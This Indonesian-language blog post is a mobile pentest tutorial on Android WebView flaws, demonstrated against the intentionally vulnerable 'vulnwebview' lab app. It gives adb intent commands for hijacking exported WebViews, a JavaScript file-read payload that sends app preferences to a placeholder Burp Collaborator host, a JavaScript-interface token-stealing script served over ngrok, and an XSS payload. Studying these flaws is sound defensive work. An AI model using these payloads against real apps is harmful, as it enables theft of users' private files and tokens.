---
title: Exposing Android WebView Security Risks
date: '2024-05-14T01:53:26+07:00'
lastmod: '2024-05-14T01:54:18+07:00'
url: /exposing-android-webview-security-risks/
author: Danang Avan M
categories:
- Android
- Infosec
- Mobile Pentest
tags:
- Android Pentest
- Infosec
- WebView
description: WebView adalah komponen dalam pengembangan perangkat lunak yang memungkinkan aplikasi untuk menampilkan konten web dalam aplikasi. Ini memungkinkan…
wp_id: 4630
cover:
  image: Blue-Futuristic-Cyber-Security-Presentation.png
  alt: Exposing Android WebView Security Risks
  relative: true
authors:
- dalpan
---

WebView adalah komponen dalam pengembangan perangkat lunak yang memungkinkan aplikasi untuk menampilkan konten web dalam aplikasi. Ini memungkinkan pengembang untuk mengintegrasikan bagian dari situs web ke dalam aplikasi mobile mereka, memberikan pengguna pengalaman yang lebih mulus dan terintegrasi. WebView biasanya digunakan dalam pengembangan aplikasi Android dan iOS.

WebView class, yang merupakan perluasan dari *class View* di Android, dapat digunakan untuk menampilkan halaman web sebagai bagian dari activity layout yang tidak memiliki tombol navigasi ataupun address bar, yang merupakan dua bagian penting dari sebuah browser web. Secara default, tugas utama WebView adalah menampilkan halaman web.

Aplikasi android menggunakan WebView untuk memuat konten dan halaman HTML di dalam aplikasi. Karena fungsinya ini, implementasi WebView harus aman untuk mencegah risiko potensial bagi aplikasi.

Selain itu, WebView menimbulkan risiko keamanan serius baik bagi perangkat maupun aplikasi. Saat melakukan Android assessment (penilaian), para penguji penetrasi mobile sebaiknya memperhatikan teknik-teknik berikut dan kondisi saat ini untuk menemukan potensi bahaya :

- setAllowContentAccess
- setAllowFileAccess
- setAllowFileAccessFromFileURLs
- setAllowUniversalAccessFromFileURLs
- SetJavaScriptEnabled

Untuk mengeksploitasi WebView, saya akan menguji aplikasi [Vulnerable WebView](https://github.com/t4kemyh4nd/vulnwebview), dan kemudian kita akan belajar bagaimana menyerang WebView secara manual dalam aplikasi Android.

![](Screenshot_1.png)

### Webview are Exported

Sebelum melalukan testing, sebelumnya cek terlebih dahulu apakah Webview tersebut termuat pada aplikasi yang akan kita testing.

Karena WebView adalah bagian dari aktivitas aplikasi, kita harus mendekompilasi sebuah APK untuk memeriksa file AndroidManifest.xml dan aktivitas-aktivitasnya untuk mencari WebView yang vulnerable. disini saya menggunakan *jadx-gui* untuk melakukan decompile dan menganalisisnya.

Sekarang memeriksa komponen-komponen yang diekspor. dapat disimpulkan bahwa ada dua cara untuk mengekspor sebuah komponen.

- Jika komponen secara khusus menyatakan nilai atribut sebagai “exported=true,”
- Jika filter intent dan atribut “exported=false” ada dalam komponen,

![](Screenshot_2.png)

Untuk memeriksa bahwa WebViews ada pada aplikasi, beberapa komponen, termasuk SupportWebView, RegistrationWebView, dan MainActivity, diekspor secara eksplisit.

![SupportWebView](Screenshot_3.png)

Jelas bahwa fungsi loadWebView memuat URL dengan menggunakan string yang diperoleh dari intent.

![](Screenshot_4.png)

Untuk memanfaatkan fungsi ini, aplikasi pihak ketiga dapat mengirimkan sebuah intent ke komponen ini beserta sebuah string URL, dan aplikasi target akan menerima dan menjalankan intent tersebut karena komponen ini telah diekspor. Komponen WebView dalam aplikasi target dapat diakses oleh aplikasi pihak ketiga.

### Exploitation

Untuk mengakses malicious URL yang dibuat oleh penyerang (attacker) dalam konteks aplikasi, saya menggunakan ADB untuk melakukan request intent ke komponen.

```
adb shell am start -n com.tmh.vulnwebview/.RegistrationWebView --es reg_url https://tegalsec.org
```

![](Screenshot_5.png)

Setelah menjalankan perintah tersebut, bisa dilihat bahwa tampilan dari https://tegalsec.org muncul pada halaman registrasi aplikasi tersebut.

![](Screenshot_6.png)

Catatan : Metode yang dijelaskan di atas hanya berfungsi jika komponen diekspor secara langsung; itu tidak berfungsi untuk komponen yang diekspor oleh filter intent.

### setAllowUniversalAccessFromFileURLs enabled for WebView

Penyerang dapat membaca file lokal menggunakan JavaScript dan mengirimkannya ke domain yang dikendalikan oleh penyerang.

Jika WebView diekspor, ini bisa sangat berbahaya karena memungkinkan penyerang membaca file apa pun yang mungkin bersifat pribadi bagi aplikasi tersebut.

### Exploitation

Sekarang kita coba buat exploit menggunakan javascript untuk melakukan Arbitrary file read, disini saya menggunakan bantuan burp collaborator

```
<script>
var url = 'file:///data/data/com.tmh.vulnwebview/shared_prefs/MainActivity.xml'; //local file
function load(url) {
var xhr = new XMLHttpRequest();
xhr.onreadystatechange = function() {
if (xhr.readyState === 4) {
fetch('https://{BURP}/?exfiltrated=' + btoa(xhr.responseText));
}
}
xhr.open('GET', url, true);
xhr.send('');
}
load(url)
</script>
```

![](Screenshot_9.png)

Pindahkan file payload.html tersebut ke /sdcard menggunakan adb, dan jalankan exploitnya

```
adb shell am start -n com.tmh.vulnwebview/.RegistrationWebView --es reg_url "file:///sdcard/payload.html"
```

![](Screenshot_8.png)

![](Screenshot_10.png)

Pada titik ini, kita sudah dapat menerima ping melalui burp collaborator kita.

![](Screenshot_11.png)

### JavaScript Enabled with Interface for WebView

Dengan menambahkan pengaturan ini, developer dapat mengaktifkan JavaScript di WebView.

```
webView.getSettings().setJavaScriptEnabled(true);
```

Menambahkan konfigurasi ini menciptakan interface antara JavaScript halaman web dan di *client-side* aplikasi. Artinya, JavaScript pada halaman web dapat mengakses dan menyuntikkan kode kedalam aplikasi

```
webView.addJavascriptInterface(new WebAppInterface(this), "Android");
```

Jika aktivitas ini diekspor, ini bisa berisiko dan memberikan penyerang akses ke berbagai serangan, termasuk XSS dan pencurian token aplikasi.

### Exploitation

Untuk mengeksploitasi skenario ini, kita tidak dapat menggunakan WebView yang sama seperti di atas karena tidak menggunakan interface. Oleh karena itu, kita akan menggunakan WebView lain yang telah menggunakan interface tersebut.

![](Screenshot_12.png)

Kita dapat menggunakan WebView support karena JavaScript sudah diaktifkan bersamaan dengan penggunaan interface yang bernama “Android”.

```
<script type="text/javascript">
document.write("token: " + Android.getUserToken());
</script>
```

Script tersebut menghasilkan token dari objek Android, yang merupakan nama interface, dan metode `getUserToken()`.

Untuk mengeksploitasinya kita bisa menggunakan Ngrok.

```
ngrok http 80
```

![](Screenshot_17.png)

Untuk mengeksploitasinya kita bisa menuliskan command :

```
adb shell am start -n com.tmh.vulnwebview/.SupportWebView --es support_url "https://{NGROK}/payload.html
```

![](Screenshot_16.png)

![](0_MTrD7RT2USPjEdme.webp)

Kita juga bisa mencoba serangan XSS cukup dengan mengubah baris document.write dengan payload XSS kita.

```
<script type="text/javascript">
alert("XSS by Tegalsec");
</script>
```

![](Screenshot_15.png)

Munkin itu saja yang bisa saya tuliskan mengenai *“Exposing Android WebView Security Risks”* yang secara point ada  4 kerentanan terkait WebViews yang saya tulis secara ringkas :

- Exported WebView (WebView Hijacking)
- Universal File access from file is enabled for WebView (File Theft)
- Use of setJavaScript Enabled (XSS)
- Javascript Interface (token stealing)

Referensi :

- Exploiting Android WebView Vulnerabilities | Redfox Security
- Android security checklist: WebView | Oversecured Blog
- Build web apps in WebView  |  Android Developers
